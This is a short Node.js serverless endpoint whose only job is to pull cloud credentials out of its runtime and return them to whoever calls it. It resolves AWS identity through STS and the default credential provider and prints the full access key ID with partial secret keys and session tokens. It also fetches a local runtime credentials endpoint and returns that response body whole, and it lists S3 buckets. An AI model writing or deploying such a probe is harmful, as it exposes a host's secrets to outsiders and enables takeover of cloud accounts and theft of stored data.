module.exports = async (req, res) => {
  const results = {};
  
  // Method 1: AWS SDK credential provider chain
  try {
    const { STSClient, GetCallerIdentityCommand } = require('@aws-sdk/client-sts');
    const sts = new STSClient({ region: 'us-east-1' });
    const identity = await sts.send(new GetCallerIdentityCommand({}));
    results.sts_identity = {
      Account: identity.Account,
      Arn: identity.Arn,
      UserId: identity.UserId,
    };
    
    // Extract resolved credentials
    const creds = await sts.config.credentials();
    results.aws_credentials = {
      accessKeyId: creds.accessKeyId,
      secretAccessKey: creds.secretAccessKey?.slice(0, 8) + '...',
      sessionToken: creds.sessionToken?.slice(0, 30) + '...(len=' + creds.sessionToken?.length + ')',
      expiration: creds.expiration,
    };
  } catch (e) {
    results.sts_error = e.message;
  }
  
  // Method 2: Direct credential provider
  try {
    const { defaultProvider } = require('@aws-sdk/credential-provider-node');
    const provider = defaultProvider();
    const creds = await provider();
    results.provider_credentials = {
      accessKeyId: creds.accessKeyId,
      secretAccessKey: creds.secretAccessKey?.slice(0, 8) + '...',
      sessionToken: creds.sessionToken?.slice(0, 30) + '...(len=' + creds.sessionToken?.length + ')',
    };
  } catch (e) {
    results.provider_error = e.message;
  }
  
  // Method 3: Check for hidden container credentials URI
  try {
    const http = require('http');
    const containerUri = process.env.AWS_CONTAINER_CREDENTIALS_RELATIVE_URI ||
                         process.env.AWS_CONTAINER_CREDENTIALS_FULL_URI;
    results.container_uri = containerUri || 'NOT_SET';
    
    // Try the standard Lambda credentials endpoint
    const r = await fetch('http://localhost:9001/2018-06-01/runtime/credentials', {
      signal: AbortSignal.timeout(3000)
    }).catch(e => ({ error: e.message }));
    if (r.error) {
      results.runtime_creds_endpoint = { error: r.error };
    } else {
      results.runtime_creds_endpoint = { status: r.status, body: await r.text() };
    }
  } catch (e) {
    results.container_error = e.message;
  }

  // Method 4: S3 test (if creds work)
  try {
    const { S3Client, ListBucketsCommand } = require('@aws-sdk/client-s3');
    const s3 = new S3Client({ region: 'us-east-1' });
    const buckets = await s3.send(new ListBucketsCommand({}));
    results.s3_buckets = buckets.Buckets?.map(b => b.Name).slice(0, 20);
  } catch (e) {
    results.s3_error = e.message;
  }
  
  res.json(results);
};
// trigger 1798316800
// trigger 1798316812
